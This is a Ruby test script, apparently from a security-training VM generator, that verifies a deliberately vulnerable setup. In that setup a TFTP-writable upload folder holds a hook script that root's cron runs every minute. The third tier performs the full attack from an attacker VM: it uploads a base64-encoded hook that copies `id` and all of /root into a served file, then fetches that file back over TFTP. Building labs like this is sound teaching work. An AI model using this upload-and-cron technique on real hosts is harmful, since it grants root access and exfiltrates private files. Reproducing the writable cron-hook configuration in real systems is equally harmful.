require 'shellwords'
require_relative '../../../../../lib/post_provision_test'

class TftpWritableCronHookTest < PostProvisionTest
  def initialize
    self.module_name = 'tftp_writable_cron_hook'
    self.module_path = get_module_path(__FILE__)
    super
  end

  # Inputs: upload_subdir, hook_name, directory, hint_filename, strings_to_leak and leaked_filenames
  # are all checked below. The exposure (address, allow_create, secure) belongs to the
  # tftpd_hpa service, which this module appends to through requires_with_params, so
  # those are read from the service's final inputs, not from this module's.
  def test_module
    super
    subdir    = self.json_inputs['upload_subdir']&.first
    hook      = self.json_inputs['hook_name']&.first
    directory = self.json_inputs['directory']&.first
    hint      = self.json_inputs['hint_filename']&.first
    flags     = self.json_inputs['strings_to_leak'] || []
    filenames = self.json_inputs['leaked_filenames'] || []

    service      = get_json_inputs('tftpd_hpa')
    service_dir  = service['directory']&.first
    addresses    = (service['address'] || []).reject(&:empty?)
    address      = addresses.find { |a| a =~ /\A(0\.0\.0\.0)?:/ } || addresses.first
    allow_create = (service['allow_create'] || []).any? { |v| v.to_s.downcase == 'true' }
    secure       = (service['secure'] || []).none? { |v| v.to_s.downcase == 'false' }
    port         = (address.to_s.split(':', 2)[1] || '69').to_i
    hook_dir     = File.join(directory.to_s, subdir.to_s)
    flag_path    = "/root/#{filenames.first}"
    cron_file    = '/etc/cron.d/tftp-firmware-apply'

    tier(1) do
      if directory == service_dir
        pass_check('directory matches the tftpd_hpa service directory', directory.to_s)
      else
        fail_check('directory matches the tftpd_hpa service directory', "module: #{directory.inspect}, service: #{service_dir.inspect}")
      end
      test_local_command('upload subdirectory exists', "test -d #{Shellwords.escape(hook_dir)} && echo isdir", 'isdir')
      test_local_command('upload subdirectory owned by tftp', "stat -c %U #{Shellwords.escape(hook_dir)}", 'tftp')
      test_local_command('tftp can write to the upload subdirectory',
                         "runuser -u tftp -- sh -c 'f=#{Shellwords.escape(hook_dir)}/.t$$; touch $f && rm -f $f && echo writable'", 'writable')
      hint_path = File.join(directory.to_s, hint.to_s)
      test_local_command('hint file is world-readable (tftpd-hpa serves only o+r files)',
                         "stat -c %a #{Shellwords.escape(hint_path)}", '644')
      test_local_command('hint file names the upload subdirectory',
                         "grep -F #{Shellwords.escape("#{subdir}/")} #{Shellwords.escape(hint_path)}", "#{subdir}/")
      test_local_command('hint file names the hook',
                         "grep -F #{Shellwords.escape(hook)} #{Shellwords.escape(hint_path)}", hook.to_s)
      test_local_command('cron file owned by root', "stat -c '%U %a' #{cron_file}", 'root 644')
      test_local_command('cron job runs the hook as root every minute',
                         "grep -E #{Shellwords.escape("^\\* \\* \\* \\* \\* root cd #{hook_dir} .*\\./#{hook}")} #{cron_file}", 'root')
      test_local_command('cron is active', 'systemctl is-active cron', 'active')
      if addresses.include?('0.0.0.0:69')
        test_local_command('tftpd-hpa listens on 0.0.0.0:69 per its defaults file',
                           'grep -E "^TFTP_ADDRESS=" /etc/default/tftpd-hpa', '"0.0.0.0:69"')
      else
        fail_check('tftpd_hpa address input includes 0.0.0.0:69', "address inputs: #{addresses.inspect}")
      end
      if allow_create
        test_local_command('tftpd-hpa runs with --create', 'grep -E "^TFTP_OPTIONS=" /etc/default/tftpd-hpa', '--create')
      else
        fail_check('tftpd_hpa allow_create input includes true', "allow_create inputs: #{service['allow_create'].inspect}")
      end
      test_local_command('flag file is root-only', "stat -c '%U:%G %a' #{Shellwords.escape(flag_path)}", 'root:root 600')
      test_local_command('flag file is not readable by tftp',
                         "runuser -u tftp -- cat #{Shellwords.escape(flag_path)} 2>&1 || echo denied", 'denied')
      flags.first(filenames.length).each_with_index do |flag, i|
        test_local_command("flag #{i + 1} is in /root/#{filenames[i]}", "cat #{Shellwords.escape("/root/#{filenames[i]}")}", flag)
      end
    end

    tier(2) do
      host, = address.to_s.split(':', 2)
      local_host = (host.to_s.empty? || host == '0.0.0.0') ? '127.0.0.1' : host
      nonce = "secgen_up_#{Time.now.to_i}_#{rand(100000)}"
      # Clients use the relative name in both modes: without --secure (another
      # vulnerability may turn it off) tftpd_hpa remaps relative names into its
      # directory, and then an absolute path works as well.
      remotes = { 'relative' => "#{subdir}/#{nonce}" }
      # one slash after the port: curl drops it, so the absolute path arrives as is
      remotes['absolute'] = "#{hook_dir}/#{nonce}_abs" unless secure
      remotes.each do |kind, remote|
        landed = File.join(hook_dir, File.basename(remote))
        run_command("printf up > /tmp/#{nonce}; curl -sS --max-time 15 -T /tmp/#{nonce} tftp://#{local_host}:#{port}/#{remote} >/dev/null 2>&1; rm -f /tmp/#{nonce}")
        test_local_command("an upload of a new file by #{kind} name lands in the upload subdirectory",
                           "test -f #{Shellwords.escape(landed)} && stat -c %U #{Shellwords.escape(landed)}", 'tftp', tier: 2)
        run_command("rm -f #{Shellwords.escape(landed)}")
      end
    end

    # Tier 3: from the attacker VM, check the hint's name is in the stock TFTP wordlist
    # (TFTP cannot list files, so that is how a student finds it), fetch the hint over
    # TFTP and take the upload folder and script name from it, upload the hook script
    # there over TFTP, let the minutely
    # root cron job run it, then fetch the result back over TFTP. The hook copies
    # everything in /root (the flag lives there, root-only 0600) plus `id` and the
    # hostname into a world-readable file in the served directory, so the proof that
    # the script ran as root crosses the network exactly as a remote attacker's would.
    tier(3) do
      name = 'root code execution via the TFTP-writable cron hook'
      resolved = resolve_attacker(name, nil, nil, 3)
      next unless resolved
      attacker, _attacker_ip, rhost = resolved

      # 1. The hint's name must be one the student's scanner tries by default.
      stock_name = 'hint_filename is in the stock tftpbrute wordlist'
      stock = run_on_system(attacker,
                            "f=/usr/share/metasploit-framework/data/wordlists/tftp.txt; " \
                            "[ -f \"$f\" ] || f=$(find / -xdev -path '*/data/wordlists/tftp.txt' 2>/dev/null | head -1); " \
                            "[ -n \"$f\" ] || { echo NO_LIST; exit 0; }; " \
                            "grep -qxF -- #{Shellwords.escape(hint.to_s)} \"$f\" && echo IN_LIST \"$f\" || echo NOT_IN_LIST \"$f\"")
      stock_out = stock[:stdout].to_s
      if stock_out.include?('NOT_IN_LIST')
        fail_check(stock_name, "#{hint} is not in #{stock_out.split.last}, so the scanner's defaults will not find it", tier: 3)
      elsif stock_out.include?('IN_LIST')
        pass_check(stock_name, "#{hint} is in #{stock_out.split.last} on #{attacker}", tier: 3)
      else
        fail_check(stock_name, "could not find the stock wordlist on #{attacker} (#{stock_out.strip[0, 200].inspect})", tier: 3)
      end

      # 2. Fetch the hint over TFTP and read the folder and script name from it, the
      #    way a student would, rather than from this module's inputs.
      # bare name, as a student would type it (works with or without --secure)
      hint_remote = hint.to_s
      hint_out = run_on_system(attacker,
                               "curl -sS --max-time 15 \"tftp://#{rhost}:#{port}/#{hint_remote}\" 2>&1",
                               timeout: 60)[:stdout].to_s
      add_evidence('hint_from_attacker', "echo #{Shellwords.escape(hint_out)}")
      found_subdir = hint_out[%r{staged in (\S+)/}, 1]
      found_hook   = hint_out[/If it finds (\S+)/, 1]
      hint_check = 'attacker reads the upload folder and script name from the hint over TFTP'
      if found_subdir == subdir && found_hook == hook
        pass_check(hint_check, "#{hint} names #{found_subdir}/#{found_hook}", tier: 3)
      else
        fail_check(hint_check, "hint fetch returned #{hint_out[0, 200].inspect}", tier: 3)
        next
      end

      nonce      = "secgen_t3_#{Time.now.to_i}_#{rand(100000)}"
      out_name   = "#{nonce}.out"
      target_out = File.join(directory.to_s, out_name)
      # Relative names, as the hint gives them: with --secure they resolve inside
      # the chroot, without it tftpd_hpa remaps them into its directory.
      upload_remote   = "#{found_subdir}/#{found_hook}"
      download_remote = out_name

      hook_script = [
        "id > #{target_out}",
        "uname -n >> #{target_out}",
        "cat /root/* >> #{target_out} 2>/dev/null",
        "chmod 644 #{target_out}",
      ].join("\n") + "\n"
      hook_b64 = Base64.strict_encode64(hook_script)

      # Upload the hook, then poll for the output over TFTP for ~2 minutes (the job
      # runs once a minute). base64-decode the script on the attacker to avoid any
      # heredoc/quoting fragility over the guest-agent transport.
      attack = <<~SH
        set -e
        echo #{hook_b64} | base64 -d > /tmp/#{nonce}.sh
        curl -sS --max-time 20 -T /tmp/#{nonce}.sh "tftp://#{rhost}:#{port}/#{upload_remote}" >/dev/null 2>&1 || true
        for i in $(seq 1 26); do
          curl -sS --max-time 10 -o /tmp/#{nonce}.out "tftp://#{rhost}:#{port}/#{download_remote}" >/dev/null 2>&1 || true
          if grep -q 'uid=' /tmp/#{nonce}.out 2>/dev/null; then break; fi
          sleep 5
        done
        echo '===SECGEN_BEGIN==='
        cat /tmp/#{nonce}.out 2>/dev/null
        echo '===SECGEN_END==='
        rm -f /tmp/#{nonce}.sh /tmp/#{nonce}.out
      SH

      result = run_on_system(attacker, attack, timeout: 220)
      body   = result[:stdout].to_s[/===SECGEN_BEGIN===\n(.*)===SECGEN_END===/m, 1].to_s
      add_evidence('tier3_fetched_over_tftp', "echo #{Shellwords.escape(body)}")
      run_command("rm -f #{Shellwords.escape(target_out)}")

      if !sentinel_pwned?(body)
        fail_check(name,
                   "no uid= line came back over TFTP within the cron window; the uploaded hook may not have run (fetched: #{body.inspect[0, 200]})",
                   tier: 3)
      elsif !privilege_matches?(body, 'root_rwx')
        fail_check(name,
                   "the hook ran but not as root (#{body[/uid=\S+/]}); <privilege>=root_rwx expects a root shell",
                   tier: 3)
      elsif flags.empty?
        pass_check(name,
                   "a TFTP-uploaded hook ran as root (#{body[/uid=\S+/]}) and its output was fetched back over TFTP",
                   tier: 3)
      elsif (missing = flags.reject { |f| body.include?(f) }).empty?
        pass_check(name,
                   "a TFTP-uploaded hook ran as root (#{body[/uid=\S+/]}) and copied the root-only flag into the served directory, fetched back over TFTP",
                   tier: 3)
      else
        fail_check(name,
                   "the hook ran as root but the expected flag string was not in the fetched /root contents (missing #{missing.length} of #{flags.length})",
                   tier: 3)
      end
    end
  end
end

TftpWritableCronHookTest.new.run
